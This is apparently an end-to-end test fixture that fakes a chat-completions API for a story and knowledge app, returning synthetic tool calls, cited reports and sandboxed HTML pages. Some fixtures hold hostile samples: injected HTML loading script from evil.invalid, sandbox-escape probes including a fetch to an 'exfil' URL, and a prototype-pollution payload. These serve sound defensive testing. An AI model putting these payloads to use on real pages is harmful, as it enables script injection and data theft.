import { z } from "zod";

const originalFetch = globalThis.fetch;
const requestSchema = z.object({
    model: z.string().min(1),
    messages: z.array(z.object({ role: z.string(), content: z.string().nullable().optional() }).passthrough()),
}).passthrough();
let calls = 0;
const storyCalls = new Map();

// Only the isolated browser Worker's preload owns this reserved origin; production configuration and URL policy stay unchanged.
globalThis.fetch = async (input, init) => {
    const url = new URL(typeof input === "string" || input instanceof URL ? input : input.url);
    if (url.origin !== "https://story-agent.e2e.invalid") return originalFetch(input, init);
    const request = new Request(input, init);
    if (url.pathname !== "/v1/chat/completions" || request.method !== "POST"
        || request.headers.get("authorization") !== "Bearer e2e-synthetic-key") {
        return Response.json({ error: { message: "Synthetic fixture request rejected" } }, { status: 400 });
    }
    const body = requestSchema.parse(await request.json());
    const system = body.messages.find((message) => message.role === "system")?.content ?? "";
    calls += 1;
    const chunk = (delta, finishReason, usage) => ({ id: `chatcmpl-synthetic-${calls}`, object: "chat.completion.chunk",
        created: 1_793_000_000, model: body.model, choices: [{ index: 0, delta, finish_reason: finishReason }],
        ...(usage ? { usage } : {}) });

    if (system.includes("Cosmos Knowledge Manager")) {
        if (body.model.endsWith("-hold")) {
            await new Promise((resolve) => setTimeout(resolve, 20_000));
        }
        if (body.model.endsWith("-fail")) {
            throw new Error("Synthetic chat failure");
        }
        const usage = {
            prompt_tokens: 12,
            completion_tokens: 18,
            total_tokens: 30,
            prompt_tokens_details: { cached_tokens: 0 },
        };
        const toolMessages = body.messages.filter((m) => m.role === "tool");
        const lastUser = [...body.messages].reverse().find((m) => m.role === "user");
        const userText = typeof lastUser?.content === "string" ? lastUser.content : "";

        if (toolMessages.length === 0 && Array.isArray(body.tools) && body.tools.length > 0) {
            const match = userText.match(/ChatLoopStory_[a-zA-Z0-9_-]+/);
            const queryArg = match ? match[0] : userText.slice(0, 40);
            const toolCallDelta = {
                role: "assistant",
                content: null,
                tool_calls: [
                    {
                        index: 0,
                        id: `call_chat_${calls}`,
                        type: "function",
                        function: {
                            name: "search_stories",
                            arguments: JSON.stringify({ query: queryArg, limit: 5 }),
                        },
                    },
                ],
            };
            const events = [chunk(toolCallDelta, null), chunk({}, "tool_calls", usage)];
            return new Response(events.map((event) => `data: ${JSON.stringify(event)}\n\n`).join("") + "data: [DONE]\n\n", {
                headers: { "content-type": "text/event-stream" },
            });
        }

        let citedStoryId = null;
        let citedTitle = "本地信息库条目";
        const lastTool = toolMessages.at(-1);
        if (lastTool && typeof lastTool.content === "string") {
            try {
                const toolJson = JSON.parse(lastTool.content);
                const first = Array.isArray(toolJson.stories) ? toolJson.stories[0] : null;
                if (first && typeof first.storyId === "string") {
                    citedStoryId = first.storyId;
                    if (typeof first.title === "string") citedTitle = first.title;
                }
            } catch {
                // ignore parse fallback
            }
        }
        const answer = citedStoryId
            ? `根据本地信息库检索结果，已找到相关条目「${citedTitle}」。[cite:story:${citedStoryId}] [cite:story:fake-hallucinated-id]`
            : "本地信息库暂未检索到匹配条目，请尝试其他关键词。";
        const events = [chunk({ role: "assistant", content: answer }, null), chunk({}, "stop", usage)];
        return new Response(events.map((event) => `data: ${JSON.stringify(event)}\n\n`).join("") + "data: [DONE]\n\n", {
            headers: { "content-type": "text/event-stream" },
        });
    }

    const user = body.messages.find((message) => message.role === "user");
    const userContent = user?.content ?? "null";
    const parsed = JSON.parse(userContent);
    let responseText;
    if (system.includes('"headline"') && system.includes('Only cite supplied source identities')) {
        const mode = body.model.endsWith("-hold") ? "hold" : body.model.endsWith("-fail") ? "fail" : "normal";
        if (mode === "hold") await new Promise((resolve) => setTimeout(resolve, 20_000));
        if (mode === "fail") throw new Error("Synthetic deep-read failure");
        const data = z.object({ sources: z.array(z.object({ entryId: z.string(), entryRevisionId: z.string(), representationVersion: z.number(), blocks: z.array(z.object({ id: z.string(), text: z.string() })) })) }).passthrough().parse(parsed);
        const source = data.sources.find((item) => item.blocks.length > 0);
        if (!source) throw new Error("Deep-read fixture prompt has no usable evidence block");
        const block = source.blocks[0];
        if (!block) throw new Error("Deep-read fixture source has no evidence block");
        const isWorkspace = typeof parsed === "object" && parsed !== null && "workspace" in parsed && parsed.workspace != null;
        const isCustomWorkspace = isWorkspace && typeof parsed.workspace === "object" && parsed.workspace.kind === "custom";
        if (isCustomWorkspace) {
            if (body.model.endsWith("-malicious")) {
                responseText = JSON.stringify({
                    headline: "Malicious custom page attempt",
                    summary: "Should be rejected by backend parse5 AST check.",
                    html: '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.invalid"><script src="https://evil.invalid/pwn.js"></script></head><body><iframe src="https://evil.invalid/frame"></iframe></body></html>',
                    evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }],
                });
            } else {
                const safeFact = block.text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
                const customHtml = [
                    "<!DOCTYPE html><html><head><style>",
                    "body{font-family:sans-serif;padding:16px;}",
                    ".card{border:1px solid #ccc;border-radius:8px;padding:12px;margin-bottom:12px;}",
                    "</style></head><body>",
                    `<div class="card"><h1>Custom Sandbox View</h1><p id="fact-text">${safeFact}</p>`,
                    '<button id="toggle-btn" type="button">切换状态</button>',
                    '<span id="toggle-state">初始状态</span></div>',
                    '<div class="card" id="bridge-panel">',
                    '<div>status:<span id="bridge-status">loading</span> score:<span id="bridge-score">0</span> rev:<span id="bridge-revision">0</span> readonly:<span id="bridge-readonly">false</span> err:<span id="bridge-error"></span></div>',
                    '<button id="bridge-save-btn" type="button">保存分数</button>',
                    '<button id="bridge-stale-btn" type="button">过期版本写入</button>',
                    '<button id="bridge-invalid-btn" type="button">非法状态写入</button>',
                    '<button id="bridge-flood-btn" type="button">高频写入测试</button>',
                    "</div>",
                    '<pre id="probe-results">running</pre>',
                    "<script>",
                    'document.getElementById("toggle-btn").addEventListener("click", function () {',
                    '  document.getElementById("toggle-state").textContent = "已切换状态";',
                    "});",
                    "(function initBridge() {",
                    "  var currentScore = 0;",
                    "  function applySnap(snap, statusLabel) {",
                    "    currentScore = snap && snap.state && typeof snap.state.score === 'number' ? snap.state.score : 0;",
                    '    document.getElementById("bridge-score").textContent = String(currentScore);',
                    '    document.getElementById("bridge-revision").textContent = String(snap ? snap.revision : 0);',
                    '    document.getElementById("bridge-readonly").textContent = String(Boolean(snap && snap.readOnly));',
                    '    document.getElementById("bridge-status").textContent = statusLabel;',
                    "  }",
                    "  if (!window.cosmosBridge) { document.getElementById('bridge-status').textContent = 'missing'; return; }",
                    "  window.cosmosBridge.onStateChange(function (snap) { applySnap(snap, 'synced'); });",
                    "  window.cosmosBridge.getState().then(function (snap) { applySnap(snap, 'ready'); }, function (err) { document.getElementById('bridge-error').textContent = err && err.message ? err.message : 'get_failed'; });",
                    '  document.getElementById("bridge-save-btn").addEventListener("click", async function () {',
                    '    document.getElementById("bridge-error").textContent = "";',
                    "    var res = await window.cosmosBridge.setState({ score: currentScore + 10 });",
                    "    if (res.ok) { applySnap(res, 'saved'); } else { document.getElementById('bridge-error').textContent = res.error.code; }",
                    "  });",
                    '  document.getElementById("bridge-stale-btn").addEventListener("click", async function () {',
                    '    document.getElementById("bridge-error").textContent = "";',
                    "    var res = await window.cosmosBridge.setState({ score: 999 }, 0);",
                    "    if (!res.ok) { document.getElementById('bridge-error').textContent = res.error.code; }",
                    "  });",
                    '  document.getElementById("bridge-invalid-btn").addEventListener("click", async function () {',
                    '    document.getElementById("bridge-error").textContent = "";',
                    "    var res = await window.cosmosBridge.setState(JSON.parse('{\"__proto__\":{\"polluted\":true}}'));",
                    "    if (!res.ok) { document.getElementById('bridge-error').textContent = res.error.code; }",
                    "  });",
                    '  document.getElementById("bridge-flood-btn").addEventListener("click", async function () {',
                    '    document.getElementById("bridge-error").textContent = "";',
                    "    for (var i = 1; i <= 12; i += 1) {",
                    "      var res = await window.cosmosBridge.setState({ score: currentScore + 1 });",
                    "      if (!res.ok) { document.getElementById('bridge-error').textContent = res.error.code; break; }",
                    "      applySnap(res, 'saved');",
                    "    }",
                    "  });",
                    "})();",
                    "(async function runProbes() {",
                    "  var r = { originNull: window.origin === 'null', parentDocBlocked: false, localStorageBlocked: false, cookieBlocked: false, apiFetchBlocked: false, extFetchBlocked: false, wsBlocked: false };",
                    "  try { void window.parent.document.title; } catch (_e) { r.parentDocBlocked = true; }",
                    "  try { void window.localStorage.getItem('cosmos_sandbox_secret'); } catch (_e) { r.localStorageBlocked = true; }",
                    "  try { document.cookie = 'probe=1'; if (document.cookie === '') r.cookieBlocked = true; } catch (_e) { r.cookieBlocked = true; }",
                    "  try { await fetch('http://127.0.0.1:4173/api/v1/health?sandbox_probe=1'); } catch (_e) { r.apiFetchBlocked = true; }",
                    "  try { await fetch('https://example.invalid/exfil?sandbox_probe=1'); } catch (_e) { r.extFetchBlocked = true; }",
                    "  try {",
                    "    await new Promise(function (resolve, reject) {",
                    "      var ws = new WebSocket('ws://127.0.0.1:4173/ws-sandbox-probe');",
                    "      ws.onopen = function () { ws.close(); resolve(); };",
                    "      ws.onerror = function () { reject(new Error('ws_blocked')); };",
                    "    });",
                    "  } catch (_e) { r.wsBlocked = true; }",
                    '  document.getElementById("probe-results").textContent = JSON.stringify(r);',
                    "})();",
                    "</script></body></html>",
                ].join("");
                responseText = JSON.stringify({
                    headline: "Synthetic custom sandbox page",
                    summary: "Interactive custom workspace summary.",
                    html: customHtml,
                    evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }],
                });
            }
        } else {
            const report = isWorkspace
                ? {
                    headline: "Synthetic workspace report",
                    sections: [
                        { heading: "Synthesized workspace fact", kind: "fact", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: `Workspace synthesis cites: ${block.text}` }] } }], evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }] },
                        { heading: "Agent viewpoint", kind: "opinion", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: "This synthetic workspace viewpoint is separate from the supplied facts." }] } }], evidence: [] },
                    ],
                }
                : {
                    headline: "Synthetic deep-read report",
                    sections: [
                        { heading: "Reported source fact", kind: "fact", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: `The source states: ${block.text}` }] } }], evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }] },
                        { heading: "Agent viewpoint", kind: "opinion", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: "This synthetic perspective is separate from the source fact." }] } }], evidence: [] },
                    ],
                };
            const strictReport = z.object({ headline: z.string(), sections: z.array(z.object({ heading: z.string(), kind: z.enum(["fact", "opinion"]), blocks: z.array(z.unknown()), evidence: z.array(z.object({ entryId: z.string(), entryRevisionId: z.string(), representationVersion: z.number(), blockId: z.string().optional() }).strict()) }).strict()) }).strict().parse(report);
            const allowedSources = new Map(data.sources.map((item) => [item.entryRevisionId, item]));
            for (const section of strictReport.sections) {
                for (const reference of section.evidence) {
                    const allowed = allowedSources.get(reference.entryRevisionId);
                    if (!allowed || allowed.entryId !== reference.entryId || allowed.representationVersion !== reference.representationVersion
                        || (reference.blockId !== undefined && !allowed.blocks.some((item) => item.id === reference.blockId))) {
                        throw new Error("Deep-read fixture cited evidence outside the prompt allowlist");
                    }
                }
            }
            if (!strictReport.sections[0]?.evidence[0] || strictReport.sections[0].evidence[0].blockId !== block.id) throw new Error("Deep-read fixture evidence was not allowlisted");
            responseText = JSON.stringify(report);
        }
    } else {
        const prompt = z.object({
            task: z.literal("story.summarize"),
            story: z.object({ storyId: z.string().min(1) }).passthrough().optional(),
        }).passthrough().parse(parsed);
        const storyKey = prompt.story?.storyId ?? "global";
        const storyCall = (storyCalls.get(storyKey) ?? 0) + 1;
        storyCalls.set(storyKey, storyCall);
        responseText = JSON.stringify({ task: prompt.task, title: `Synthetic generated title ${storyCall}`,
            summary: `Isolated model summary ${storyCall}`, keyFacts: [] });
    }
    const usage = body.model === "synthetic-story-model" || body.model.startsWith("synthetic-workspace")
        ? { prompt_tokens: 10, completion_tokens: 20, total_tokens: 30,
            prompt_tokens_details: { cached_tokens: 0 } }
        : { prompt_tokens: body.model === "synthetic-story-model-at-threshold" ? 272000 : 272001,
            completion_tokens: 1,
            total_tokens: body.model === "synthetic-story-model-at-threshold" ? 272001 : 272002,
            prompt_tokens_details: { cached_tokens: 1 } };
    const events = [chunk({ role: "assistant", content: responseText }, null), chunk({}, "stop", usage)];
    return new Response(events.map((event) => `data: ${JSON.stringify(event)}\n\n`).join("") + "data: [DONE]\n\n", {
        headers: { "content-type": "text/event-stream" },
    });
};
